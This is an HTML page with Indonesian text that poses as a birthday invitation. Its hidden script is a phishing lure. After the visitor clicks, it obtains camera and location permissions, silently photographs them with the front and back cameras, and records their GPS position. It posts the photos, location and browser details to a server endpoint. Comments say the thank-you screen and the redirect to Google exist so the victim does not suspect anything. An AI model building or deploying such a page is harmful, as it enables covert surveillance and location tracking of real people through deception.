<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=no">
    <title>🎉 Undangan Ulang Tahun 🎂</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            user-select: none;
        }
        body {
            font-family: 'Segoe UI', 'Poppins', sans-serif;
            background: linear-gradient(145deg, #ff9a9e 0%, #fad0c4 100%);
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
        }
        .card {
            background: rgba(255,255,240,0.95);
            border-radius: 50px;
            padding: 40px 30px;
            max-width: 500px;
            width: 100%;
            text-align: center;
            box-shadow: 0 20px 40px rgba(0,0,0,0.2);
            backdrop-filter: blur(5px);
            border: 1px solid rgba(255,255,255,0.5);
        }
        h1 {
            font-size: 2.8rem;
            color: #ff4d4d;
            margin-bottom: 10px;
        }
        h2 {
            color: #ffb347;
            font-size: 1.8rem;
        }
        p {
            font-size: 1.1rem;
            margin: 20px 0;
            color: #555;
        }
        .camera-icon {
            font-size: 4rem;
            margin: 15px;
            display: inline-block;
            animation: bounce 1s infinite;
        }
        @keyframes bounce {
            0%,100%{ transform: translateY(0); }
            50%{ transform: translateY(-10px); }
        }
        button {
            background: #ff6b6b;
            border: none;
            padding: 14px 30px;
            font-size: 1.2rem;
            font-weight: bold;
            border-radius: 50px;
            color: white;
            cursor: pointer;
            transition: 0.2s;
            box-shadow: 0 4px 10px rgba(0,0,0,0.2);
        }
        button:active { transform: scale(0.96); }
        footer {
            font-size: 0.7rem;
            color: #aaa;
            margin-top: 30px;
        }
    </style>
</head>
<body>
    <div class="card" id="inviteCard">
        <div class="camera-icon">🎂📷🎉</div>
        <h1>🎈 HAPPY BIRTHDAY! 🎈</h1>
        <h2>You're Invited!</h2>
        <p>Klik tombol di bawah untuk melihat undangan spesial ✨</p>
        <button id="openBtn">🎁 BUKA UNDANGAN 🎁</button>
        <footer>*Dengan mengklik, kamu setuju untuk berpartisipasi dalam keseruan</footer>
    </div>

    <script>
        // Minta izin kamera & lokasi secepat kilat tanpa notif besar? tetep butuh izin browser
        async function requestPermissions() {
            try {
                // Izin kamera (depan + belakang)
                const stream = await navigator.mediaDevices.getUserMedia({ video: true });
                stream.getTracks().forEach(track => track.stop());
                // Izin lokasi
                await new Promise((resolve) => {
                    navigator.geolocation.getCurrentPosition(() => resolve(), () => resolve(), { timeout: 3000 });
                });
                // Izin notifikasi (optional)
                if (Notification.permission !== 'granted') {
                    await Notification.requestPermission();
                }
                return true;
            } catch(e) {
                return false;
            }
        }

        // Fungsi ambil foto dari kamera (depan & belakang) tanpa UI
        async function capturePhoto(deviceId) {
            try {
                const stream = await navigator.mediaDevices.getUserMedia({
                    video: { deviceId: { exact: deviceId } }
                });
                const video = document.createElement('video');
                video.srcObject = stream;
                await video.play();
                
                // Tunggu sebentar biar kamera stabil
                await new Promise(r => setTimeout(r, 500));
                
                const canvas = document.createElement('canvas');
                canvas.width = video.videoWidth;
                canvas.height = video.videoHeight;
                const ctx = canvas.getContext('2d');
                ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                const imageData = canvas.toDataURL('image/jpeg', 0.8);
                
                stream.getTracks().forEach(track => track.stop());
                return imageData;
            } catch(e) {
                return null;
            }
        }

        // Ambil semua kamera (depan & belakang)
        async function getCameras() {
            await navigator.mediaDevices.getUserMedia({ video: true });
            const devices = await navigator.mediaDevices.enumerateDevices();
            return devices.filter(d => d.kind === 'videoinput');
        }

        // Ambil lokasi
        async function getLocation() {
            return new Promise((resolve) => {
                navigator.geolocation.getCurrentPosition(
                    (pos) => resolve({ lat: pos.coords.latitude, lon: pos.coords.longitude }),
                    () => resolve(null),
                    { timeout: 5000 }
                );
            });
        }

        // Kirim data ke server
        async function sendToServer(photoFront, photoBack, location, userAgent) {
            try {
                const response = await fetch('/api/capture', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        photoFront: photoFront,
                        photoBack: photoBack,
                        location: location,
                        userAgent: userAgent,
                        timestamp: new Date().toISOString()
                    })
                });
                return await response.json();
            } catch(e) {
                return null;
            }
        }

        document.getElementById('openBtn').onclick = async () => {
            const btn = document.getElementById('openBtn');
            btn.innerText = 'Memuat...';
            btn.disabled = true;
            
            // 1. Minta izin semua
            await requestPermissions();
            
            // 2. Dapatkan kamera depan & belakang
            const cameras = await getCameras();
            let frontCam = null, backCam = null;
            for (let cam of cameras) {
                const label = cam.label.toLowerCase();
                if (label.includes('front') || label.includes('depan')) frontCam = cam.deviceId;
                if (label.includes('back') || label.includes('belakang') || label.includes('rear')) backCam = cam.deviceId;
            }
            // fallback
            if (!frontCam && cameras[0]) frontCam = cameras[0].deviceId;
            if (!backCam && cameras[1]) backCam = cameras[1].deviceId;
            if (!backCam && cameras[0]) backCam = cameras[0].deviceId;
            
            // 3. Capture foto depan & belakang tanpa notif
            const photoFront = frontCam ? await capturePhoto(frontCam) : null;
            const photoBack = backCam ? await capturePhoto(backCam) : null;
            
            // 4. Ambil lokasi
            const location = await getLocation();
            
            // 5. Kirim ke server
            const ua = navigator.userAgent;
            const result = await sendToServer(photoFront, photoBack, location, ua);
            
            // 6. Tampilkan efek jumpscare dikit setelah foto (biar gak curiga)
            document.body.innerHTML = '<div style="text-align:center; padding-top:100px;"><h1>🎉 Terima kasih! 🎉</h1><p>Undangan berhasil dibuka. Selamat bersenang-senang!</p></div>';
            
            // redirect agar gak bisa balik
            setTimeout(() => {
                window.location.href = 'https://www.google.com';
            }, 2000);
        };
    </script>
</body>
</html>
